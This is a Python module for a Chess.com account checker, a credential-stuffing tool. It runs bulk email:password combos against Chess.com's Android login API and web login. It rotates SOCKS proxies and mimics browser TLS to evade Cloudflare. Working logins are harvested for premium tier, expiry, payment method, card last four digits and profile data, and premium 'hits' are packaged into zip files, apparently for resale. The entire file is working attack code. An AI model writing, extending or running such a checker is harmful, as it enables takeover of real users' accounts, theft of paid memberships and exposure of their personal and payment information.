"""Chess.com checker — requests-only, Chrome TLS impersonation.

Route primary (Android config analysed as text 2026-12-15,
dummy-proven via owned egress 18085: 404 Authentication
Failed/User not found, no captcha): POST
api.chess.com/v1/users/login?signed=Android4.10.4
{factorIdentifier,password,deviceId,clientId} Android UA ->
access_token -> POST /v1/membership/android?type=sync Bearer
{is_premium,sku,expires}. is_premium=1+future expiry=Hit,
0=Free explicit, missing=plan unknown never stocked.
Web fallback: GET www.chess.com/login (curl_cffi chrome TLS) -> CSRF _token
-> POST /login_check {_username,_password,_remember_me,
_target_path,turnstile_token:'',_token}. Wrong password =
302 /login + "This password is incorrect." Cloudflare
challenge (403 cf-mitigated) on some egress = bot_blocked,
password NOT proven wrong. Success = redirect away from
/login; capture from /settings/membership + /home +
api.chess.com/pub/player/{username}(/stats): membership
tier Gold/Platinum/Diamond = premium, expiry/DaysLeft/
auto-renew/payment when shown, ratings, country, joined,
followers, status; missing hidden. Login alone with no
membership evidence = plan unknown, never Free/stocked.
2FA/problem excluded from stock.
"""
from __future__ import annotations
import json, os, re, secrets, threading, time, uuid
from datetime import datetime, timezone
import streamcheck as sc

SERVICE = "Chess.com"; EMOJI = "♟️"; CMD = "chess"
TV_CMD = "chess"
BULK_CAP = 500; BULK_CONCURRENCY = 4; GATE_START = 2
BULK_DELAY_S = 0.5
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.chess.com"
parse_chess_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

def parse_chess_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=())
def extract_chess_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "CHESS_PROXIES",
    "socks5h://127.0.0.1:18085,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18083"
).split(",") if p.strip()]
_bad_until = {}; _lock = threading.Lock(); _rr = [0]
def _proxy_order():
    # Cooling fix 2026-12-16: 68/min tripped Cloudflare on
    # every egress; the old fallback then reused benched IPs
    # anyway (4 tries + web POST per account), keeping the
    # challenge alive and freezing the batch in 60s cooling.
    # Now: round-robin over un-benched egress only; empty =
    # circuit open, caller returns bot_blocked instantly and
    # the batch requeues instead of hammering challenged IPs.
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES)); bad = dict(_bad_until)
    ordered = _PROXIES[start:] + _PROXIES[:start]
    return [p for p in ordered if bad.get(p, 0) <= now]
def _mark_bad(proxy):
    if proxy:
        with _lock:
            _bad_until[proxy] = time.time() + 120

def _session(proxy=None):
    return sc.make_session(BASE, BASE + "/", proxy=proxy)

def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}

_TIERS = ("diamond", "platinum", "gold")

_SENSITIVE={"token","access_token","password","email","session","secret","authorization","cookie","refresh_token"}
def _flatten(obj,prefix="",out=None,depth=0):
    out={} if out is None else out
    if depth>4: return out
    if isinstance(obj,dict):
        for k,v in obj.items():
            key="%s.%s"%(prefix,k) if prefix else str(k)
            if isinstance(v,(dict,list)): _flatten(v,key,out,depth+1)
            elif v not in (None,"",[],{}): out[key]=v
    elif isinstance(obj,list):
        for i,v in enumerate(obj[:10]): _flatten(v,"%s[%d]"%(prefix,i),out,depth+1)
    return out
def _extra_fields(*bodies):
    flat={}
    for b in bodies:
        if isinstance(b,(dict,list)): flat.update(_flatten(b))
    parts=[]
    for k in sorted(flat):
        leaf=k.rsplit(".",1)[-1].split("[")[0].lower()
        if leaf in _SENSITIVE: continue
        v=flat[k]
        if isinstance(v,str) and "@" in v: continue
        parts.append("%s: %s"%(k,str(v)[:80]))
    return ", ".join(parts[:80]) or None
def _best(stats,key):
    v=stats.get(key) if isinstance(stats,dict) else None
    if isinstance(v,dict):
        b=v.get("best") or {}
        return b.get("rating")
    return None


def _find(patterns, text):
    for pat in patterns:
        m = re.search(pat, text or "", re.I)
        if m:
            return m.group(1).strip()
    return None

def build_capture(email, membership_html="", home_html="",
                  player=None, stats=None, live_check=None):
    html = (membership_html or "") + "\n" + (home_html or "")
    player = player if isinstance(player, dict) else {}
    stats = stats if isinstance(stats, dict) else {}
    username = player.get("username") or _find([
        r'"username"\s*:\s*"([A-Za-z0-9_-]{2,40})"',
        r'/member/([A-Za-z0-9_-]{2,40})["\']',
        r'"userName"\s*:\s*"([A-Za-z0-9_-]{2,40})"'], html)
    tier = _find([
        r'"membership(?:Type|_type)?"\s*:\s*"(diamond|platinum|gold|basic|free)"',
        r'"membership"\s*:\s*\{[^}]*"type"\s*:\s*"(diamond|platinum|gold|basic|free)"',
        r'(diamond|platinum|gold)\s+membership',
        r'current\s+(?:plan|membership)[^<]{0,60}?(diamond|platinum|gold)',
        r'"tier"\s*:\s*"(diamond|platinum|gold|basic|free)"'], html)
    tier = tier.lower() if tier else None
    expiry_raw = _find([
        r'"(?:expires_at|expiry|expiration|renewal_date|next_billing|current_period_end)"\s*:\s*"?([0-9]{4}-[0-9]{2}-[0-9]{2})',
        r'(?:renews|expires|valid until|next billing)[^0-9]{0,40}([0-9]{4}-[0-9]{2}-[0-9]{2})',
        r'(?:renews|expires) on\s+([A-Za-z]+ [0-9]{1,2}, [0-9]{4})'], html)
    expiry = sc.fmt_date(expiry_raw) if expiry_raw else None
    days = sc.days_left(expiry) if expiry else None
    cancelled = True if re.search(
        r'(membership|subscription)[^<]{0,80}(cancelled|canceled|will not renew|auto-?renew off)',
        html, re.I) else None
    expired = True if (days is not None and days < 0) or re.search(
        r'(membership|subscription)[^<]{0,60}\b(expired|ended)\b',
        html, re.I) else None
    if tier in _TIERS and not expired:
        is_premium = True
    elif expired or tier in ("basic", "free"):
        is_premium = False
    else:
        is_premium = None
    twofa = True if re.search(
        r'two[- ]factor[^<]{0,60}(enabled|on\b)', html, re.I) else None
    problem = True if re.search(
        r'account[^<]{0,60}(banned|suspended|disabled|locked|closed|restricted)',
        html, re.I) or str(player.get("status") or "").lower() in (
        "closed", "banned") else None
    def rating(key):
        v = stats.get(key)
        if isinstance(v, dict):
            last = v.get("last") or {}
            return last.get("rating")
        return None
    def record(key):
        v = stats.get(key)
        if isinstance(v, dict) and isinstance(v.get("record"), dict):
            r = v["record"]
            return "%sW/%sL/%sD" % (r.get("win", 0), r.get("loss", 0),
                                    r.get("draw", 0))
        return None
    joined = player.get("joined")
    member_since = None
    if isinstance(joined, (int, float)) and joined > 0:
        member_since = datetime.fromtimestamp(
            joined, timezone.utc).strftime("%Y-%m-%d")
    country = None
    c = str(player.get("country") or "")
    m = re.search(r'/country/([A-Za-z]{2})$', c)
    if m:
        country = sc.country_label(m.group(1))
    payment = _find([
        r'"payment(?:Method|_method)?"\s*:\s*"([^"]{2,40})"',
        r'(visa|mastercard|amex|paypal|apple pay|google play)[^<]{0,30}(?:\*{2,}|ending|••)[ ]?([0-9]{4})'], html)
    last4 = _find([r'(?:\*{2,}|ending in|••)[ ]?([0-9]{4})\b'], html)
    price = _find([
        r'"price"\s*:\s*"?([0-9]+(?:\.[0-9]{2})?)"?',
        r'\$\s*([0-9]+(?:\.[0-9]{2})?)\s*/\s*(?:month|year|mo|yr)'], html)
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else
                       "Plan unknown"),
        "plan": ("Chess.com " + tier.title() if tier in _TIERS
                 else "Basic" if tier in ("basic", "free") else None),
        "subscription_status": ("Expired" if expired else
                                "Cancelled" if cancelled else
                                "Active" if is_premium else None),
        "active": True if is_premium else (False if expired else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else (False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry,
        "days_left": days,
        "auto_renew": (False if cancelled else
                       True if re.search(r'auto-?renew[^<]{0,40}\bon\b',
                                         html, re.I) else None),
        "expired": expired,
        "twofa": twofa,
        "problem": problem,
        "username": username,
        "name": player.get("name"),
        "status": player.get("status"),
        "country": country,
        "location": player.get("location"),
        "followers": player.get("followers"),
        "member_since": member_since,
        "last_online": (datetime.fromtimestamp(
            player["last_online"], timezone.utc).strftime("%Y-%m-%d")
            if isinstance(player.get("last_online"), (int, float))
            and player["last_online"] > 0 else None),
        "rating_rapid": rating("chess_rapid"),
        "rating_blitz": rating("chess_blitz"),
        "rating_bullet": rating("chess_bullet"),
        "rating_daily": rating("chess_daily"),
        "record_rapid": record("chess_rapid"),
        "record_blitz": record("chess_blitz"),
        "record_bullet": record("chess_bullet"),
        "record_daily": record("chess_daily"),
        "best_rapid": _best(stats,"chess_rapid"),
        "best_blitz": _best(stats,"chess_blitz"),
        "best_bullet": _best(stats,"chess_bullet"),
        "best_daily": _best(stats,"chess_daily"),
        "rating_puzzle": ((stats.get("puzzle_rush") or {}).get("best") or {}).get("score") if isinstance(stats.get("puzzle_rush"),dict) else None,
        "title": player.get("title"),
        "avatar": player.get("avatar"),
        "is_streamer": player.get("is_streamer"),
        "league": player.get("league"),
        "verified": player.get("verified"),
        "extra_fields": _extra_fields(player, stats),
        "payment": payment,
        "last4": last4,
        "price": price,
        "email_masked": sc.mask_email(email),
        "account_id": player.get("player_id"),
        "login_route": "www.chess.com/login_check (TLS chrome)",
        "live_check": live_check,
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items()
            if v not in (None, "", [], {})}

# --- Android app route (config text-only, own implementation) ---
_ANDROID_CLIENT_ID = "1bc9f2f2-4961-11ed-8971-f9a8d47c7a48"
def _android_headers(dev, token=None):
    h = {"user-agent": "Chesscom-Android/4.10.4-googleplay "
         "(Android/12; M2004J19C; en_GB)",
         "x-chesscom-ps-id": str(uuid.uuid4()),
         "x-chesscom-device-id": dev,
         "x-chesscom-bucketing-id": dev,
         "x-client-version": "Android4.10.4",
         "accept-language": "en-GB",
         "content-type": "application/x-www-form-urlencoded"}
    if token:
        h["authorization"] = "Bearer " + token
    return h
def _deep(obj, keys):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k in keys and v not in (None, "", [], {}):
                return v
        for v in obj.values():
            r = _deep(v, keys)
            if r not in (None, "", [], {}):
                return r
    elif isinstance(obj, list):
        for v in obj:
            r = _deep(v, keys)
            if r not in (None, "", [], {}):
                return r
    return None
def build_capture_android(email, login=None, membership=None):
    objs = [o for o in (membership, login) if isinstance(o, (dict, list))]
    def f(*keys):
        for o in objs:
            v = _deep(o, set(keys))
            if v not in (None, "", [], {}):
                return v
        return None
    is_prem_raw = f("is_premium", "isPremium", "premium")
    sku = f("sku", "plan_name", "planName", "membership_type",
            "membershipType", "tier")
    exp_raw = f("expires", "expiry", "expires_at", "expiration")
    expiry = None
    if isinstance(exp_raw, (int, float)) and exp_raw > 0:
        ts = exp_raw / 1000 if exp_raw > 10**12 else exp_raw
        expiry = datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%d")
    elif exp_raw:
        expiry = sc.fmt_date(exp_raw)
    days = sc.days_left(expiry) if expiry else None
    prem_flag = is_prem_raw in (1, True, "1", "true", "True")
    free_flag = is_prem_raw in (0, False, "0", "false", "False")
    expired = True if (days is not None and days < 0) else None
    if prem_flag and not expired:
        is_premium = True
    elif free_flag or expired:
        is_premium = False
    elif sku and str(sku).lower() not in ("basic", "free", "none"):
        is_premium = True if not expired else False
    else:
        is_premium = None
    tier = None
    sku_s = str(sku or "").lower()
    for t in _TIERS:
        if t in sku_s:
            tier = t; break
    auto = f("auto_renew", "autoRenew", "will_renew", "recurring")
    if isinstance(auto, str):
        auto = auto.lower() in ("1", "true", "yes")
    joined = f("joined", "member_since", "created_at", "date_joined")
    member_since = None
    if isinstance(joined, (int, float)) and joined > 0:
        ts = joined / 1000 if joined > 10**12 else joined
        member_since = datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%d")
    elif joined:
        member_since = sc.fmt_date(joined)
    country_raw = f("country_code", "countryCode", "country")
    country = None
    if country_raw:
        m = re.search(r'([A-Za-z]{2})$', str(country_raw))
        country = sc.country_label(m.group(1)) if m else str(country_raw)
    status = f("status", "account_status")
    problem = True if str(status or "").lower() in (
        "closed", "banned", "suspended", "disabled") else None
    cap = {
        "membership": ("Premium" if is_premium else
                       "Free" if is_premium is False else "Plan unknown"),
        "plan": ("Chess.com " + tier.title() if tier else
                 str(sku) if sku and is_premium else
                 "Basic" if is_premium is False else None),
        "sku": str(sku) if sku else None,
        "subscription_status": ("Expired" if expired else
                                "Active" if is_premium else None),
        "active": True if is_premium else (False if expired else None),
        "is_premium": is_premium,
        "plan_active": True if is_premium else (False if expired else None),
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry, "days_left": days,
        "auto_renew": auto if isinstance(auto, bool) else None,
        "expired": expired, "problem": problem,
        "username": f("username", "user_name", "handle"),
        "name": f("name", "full_name", "display_name"),
        "status": status if isinstance(status, str) else None,
        "country": country,
        "member_since": member_since,
        "email_masked": sc.mask_email(email),
        "extra_fields": _extra_fields(membership, login),
        "account_id": f("user_id", "player_id", "id"),
        "login_route": "api.chess.com Android login+membership",
        "live_check": "android login ok; membership sync",
        "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items() if v not in (None, "", [], {})}
def _check_android_once(email, password, proxy):
    s = _session(proxy); dev = secrets.token_hex(16)
    try:
        # direct post: sc.request blind-retries timeouts, which
        # resends the login POST and doubles a tarpitted egress
        # to 30s/account (cooling storm 2026-12-16)
        r = s.post(
            "https://api.chess.com/v1/users/login?signed=Android4.10.4",
            data={"factorIdentifier": email, "password": password,
                  "deviceId": dev, "clientId": _ANDROID_CLIENT_ID},
            headers=_android_headers(dev), timeout=(5,10))
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "Chess Android login network error.", email)
    text = r.text or ""
    if r.status_code == 429:
        return _fail("rate_limited", "Chess rate-limited (429).", email)
    if r.headers.get("cf-mitigated") == "challenge" or \
            "just a moment" in text.lower()[:2000]:
        return _fail("bot_blocked",
                     "Chess Cloudflare challenge — password NOT proven wrong.", email)
    body = sc.resp_json(r)
    if not isinstance(body, dict):
        return _fail("bot_blocked",
                     "Chess Android login HTTP %s non-JSON — password NOT proven wrong."
                     % r.status_code, email)
    msg = str(body.get("message") or body.get("error") or "")
    if body.get("status") == "error" or r.status_code in (400, 401, 403, 404):
        low = msg.lower()
        if any(w in low for w in ("two-factor", "two factor", "verification code", "otp")):
            cap = build_capture_android(email, body)
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "Chess.com 2FA required.", "email": email,
                    "capture": cap, "token": None}
        if any(w in low for w in ("banned", "suspended", "disabled", "locked", "closed")):
            cap = build_capture_android(email, body)
            cap["problem"] = True; cap["problem_reason"] = msg[:120]
            return {"alive": True, "verdict": "problem",
                    "detail": "Chess.com account problem.", "email": email,
                    "capture": cap, "token": None}
        if any(w in low for w in ("authentication failed", "user not found",
                                  "password", "invalid", "not found",
                                  "incorrect", "credentials")):
            return _fail("wrong_password",
                         "Chess.com mail/password doesn't match.", email)
        return _fail("bot_blocked",
                     "Chess Android login rejected (%s) — password NOT proven wrong."
                     % (msg[:80] or r.status_code), email)
    token = _deep(body, {"access_token", "accessToken", "token"})
    if not token:
        return _fail("bot_blocked",
                     "Chess Android login no token — password NOT proven wrong.", email)
    membership = None
    try:
        r2 = sc.request(s, "post",
            "https://api.chess.com/v1/membership/android?type=sync&signed=Android4.10.4",
            data={}, headers=_android_headers(dev, str(token)), timeout=(5,10))
        mb = sc.resp_json(r2)
        if isinstance(mb, (dict, list)):
            membership = mb
    except Exception:
        pass
    cap = build_capture_android(email, body, membership)
    # Public player/stats enrich when username known.
    username = cap.get("username")
    if username and cap.get("is_premium") is not False:
        player = stats = None
        for ep in ("player/" + str(username), "player/" + str(username) + "/stats"):
            try:
                rr = sc.request(s, "get", "https://api.chess.com/pub/" + ep, timeout=(5,8))
                if rr.status_code == 200:
                    if "stats" in ep: stats = sc.resp_json(rr)
                    else: player = sc.resp_json(rr)
            except Exception:
                pass
        if player or stats:
            extra = build_capture(email, player=player, stats=stats)
            for k, v in extra.items():
                if k == "extra_fields" and cap.get(k) and v:
                    cap[k] = cap[k] + ", " + v
                else:
                    cap.setdefault(k, v)
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "Chess.com account problem.", "email": email,
                "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "Chess.com Android login ok.", "email": email,
            "capture": cap, "token": None}


def _check_once(email, password, session=None):
    if session is None:
        order = _proxy_order()
        if not order:
            return _fail("bot_blocked",
                         "Chess egress pool cooling down — "
                         "password NOT proven wrong.", email)
        session = _session(order[0])
    s = session
    try:
        r = sc.request(s, "get", BASE + "/login", timeout=25)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "Chess.com login page network error (%s)."
                     % type(exc).__name__, email)
    if r.status_code == 429:
        return _fail("rate_limited", "Chess.com rate-limited (429).", email)
    if r.headers.get("cf-mitigated") == "challenge" or \
            "just a moment" in (r.text or "").lower()[:2000]:
        return _fail("bot_blocked",
                     "Chess.com Cloudflare challenge — "
                     "password NOT proven wrong.", email)
    m = re.search(r'name="_token"[^>]*value="([^"]+)"', r.text or "")
    if not m:
        return _fail("bot_blocked",
                     "Chess.com login form not found (HTTP %s) — "
                     "password NOT proven wrong." % r.status_code, email)
    try:
        r2 = sc.request(
            s, "post", BASE + "/login_check",
            data={"_username": email, "_password": password,
                  "_remember_me": "1",
                  "_target_path": BASE + "/home",
                  "turnstile_token": "", "_token": m.group(1)},
            headers={"Referer": BASE + "/login"},
            timeout=25, allow_redirects=False)
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name
                     else "network_error",
                     "Chess.com login network error (%s)."
                     % type(exc).__name__, email)
    if r2.status_code == 429:
        return _fail("rate_limited", "Chess.com rate-limited (429).", email)
    if r2.headers.get("cf-mitigated") == "challenge" or \
            "just a moment" in (r2.text or "").lower()[:2000]:
        return _fail("bot_blocked",
                     "Chess.com Cloudflare challenge on login — "
                     "password NOT proven wrong.", email)
    loc = r2.headers.get("location") or ""
    if r2.status_code in (301, 302, 303, 307, 308) and "/login" in loc:
        # Follow once to read the verdict text.
        try:
            r3 = sc.request(s, "get", loc, timeout=25)
            text = (r3.text or "").lower()
        except Exception:
            text = ""
        if "password is incorrect" in text or \
                "invalid" in text or "not recognized" in text:
            return _fail("wrong_password",
                         "Chess.com mail/password doesn't match.", email)
        if "two-factor" in text or "verification code" in text:
            cap = build_capture(email, live_check="2FA gate")
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "Chess.com 2FA required.",
                    "email": email, "capture": cap, "token": None}
        return _fail("bot_blocked",
                     "Chess.com login bounced to /login without a "
                     "verdict — password NOT proven wrong.", email)
    if r2.status_code not in (200, 301, 302, 303, 307, 308):
        cls = sc.classify_error(SERVICE, r2.status_code, r2.text or "")
        if cls:
            return _fail(cls[0], cls[1], email)
        return _fail("bot_blocked",
                     "Chess.com login HTTP %s — password NOT proven "
                     "wrong." % r2.status_code, email)
    # Logged in: capture membership + home + public player/stats.
    notes = ["login ok"]
    membership_html = home_html = ""
    for path in ("/settings/membership", "/home"):
        try:
            rr = sc.request(s, "get", BASE + path, timeout=25)
            if rr.status_code == 200 and "/login" not in str(rr.url):
                if "membership" in path:
                    membership_html = rr.text or ""
                else:
                    home_html = rr.text or ""
                notes.append(path + " ok")
        except Exception:
            pass
    cap0 = build_capture(email, membership_html, home_html)
    username = cap0.get("username")
    player = stats = None
    if username:
        for ep in ("player/" + username, "player/" + username + "/stats"):
            try:
                rr = sc.request(s, "get",
                                "https://api.chess.com/pub/" + ep,
                                timeout=20)
                if rr.status_code == 200:
                    body = sc.resp_json(rr)
                    if "stats" in ep:
                        stats = body
                    else:
                        player = body
                    notes.append(ep.split("/")[-1] + " ok")
            except Exception:
                pass
    cap = build_capture(email, membership_html, home_html,
                        player, stats, live_check="; ".join(notes))
    if cap.get("twofa") is True:
        return {"alive": True, "verdict": "twofa",
                "detail": "Chess.com 2FA enabled.",
                "email": email, "capture": cap, "token": None}
    if cap.get("problem") is True:
        return {"alive": True, "verdict": "problem",
                "detail": "Chess.com account problem.",
                "email": email, "capture": cap, "token": None}
    return {"alive": True, "verdict": "alive",
            "detail": "Chess.com login ok.", "email": email,
            "capture": cap, "token": None}

_ROTATE = ("rate_limited", "captcha", "bot_blocked",
           "network_error", "network_timeout", "geo_blocked")

def check_chess_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session=session)
    # Max 3 egress tries; NO web fallback on infra (2026-12-16:
    # www login POST is Cloudflare-challenged on every egress
    # too — the extra POST only kept the challenge alive).
    # All egress benched = instant bot_blocked, batch requeues
    # and retries after the 120s bench instead of cooling.
    order = _proxy_order()
    if not order:
        return _fail("bot_blocked",
                     "Chess egress pool cooling down — "
                     "password NOT proven wrong.", email)
    last = None
    for proxy in order[:3]:
        last = _check_android_once(email, password, proxy)
        if last.get("verdict") not in _ROTATE:
            return last
        _mark_bad(proxy)
    return last

def check_chess_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "Chess.com cookie check not supported; use mail:pass.")

def try_chess_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "Chess.com has no TV code login."}

CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"), ("SKU", "sku"),
    ("Status", "subscription_status"), ("Active", "active"),
    ("Premium", "is_premium"), ("Expiry", "expiry"),
    ("DaysLeft", "days_left"), ("AutoRenew", "auto_renew"),
    ("Expired", "expired"), ("2FA", "twofa"),
    ("Problem", "problem"), ("Username", "username"),
    ("Name", "name"), ("Account status", "status"),
    ("Country", "country"), ("Location", "location"),
    ("Followers", "followers"), ("Member since", "member_since"),
    ("Last online", "last_online"),
    ("Rapid rating", "rating_rapid"),
    ("Blitz rating", "rating_blitz"),
    ("Bullet rating", "rating_bullet"),
    ("Daily rating", "rating_daily"),
    ("Rapid record", "record_rapid"),
    ("Blitz record", "record_blitz"),
    ("Bullet record", "record_bullet"),
    ("Daily record", "record_daily"),
    ("Best rapid", "best_rapid"), ("Best blitz", "best_blitz"),
    ("Best bullet", "best_bullet"), ("Best daily", "best_daily"),
    ("Puzzle rush best", "rating_puzzle"),
    ("Title", "title"), ("Avatar", "avatar"),
    ("Streamer", "is_streamer"), ("League", "league"),
    ("Verified", "verified"),
    ("Payment", "payment"), ("Last4", "last4"),
    ("Price", "price"), ("Extra fields", "extra_fields"),
    ("Email", "email_masked"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "days_left", "auto_renew"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "sku", "subscription_status", "active",
      "is_premium", "expiry", "days_left", "auto_renew",
      "expired", "payment", "last4", "price")),
    ("Account", "user", "👤",
     ("username", "name", "status", "country", "location",
      "followers", "member_since", "last_online",
      "rating_rapid", "rating_blitz", "rating_bullet",
      "rating_daily", "record_rapid", "record_blitz",
      "record_bullet", "record_daily", "best_rapid", "best_blitz",
      "best_bullet", "best_daily", "rating_puzzle", "title",
      "avatar", "is_streamer", "league", "verified",
      "extra_fields", "email_masked", "twofa", "problem",
      "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]

def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)

def format_chess_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)

def format_chess_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)

def format_chess_progress(done, total, hits=0, premium=0,
                          free=0, failed=0, stage="checking",
                          skipped=0, elapsed_s=None,
                          last_hits=None, bad=None, errors=None,
                          on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)

def format_chess_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)

def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)

def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)

def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
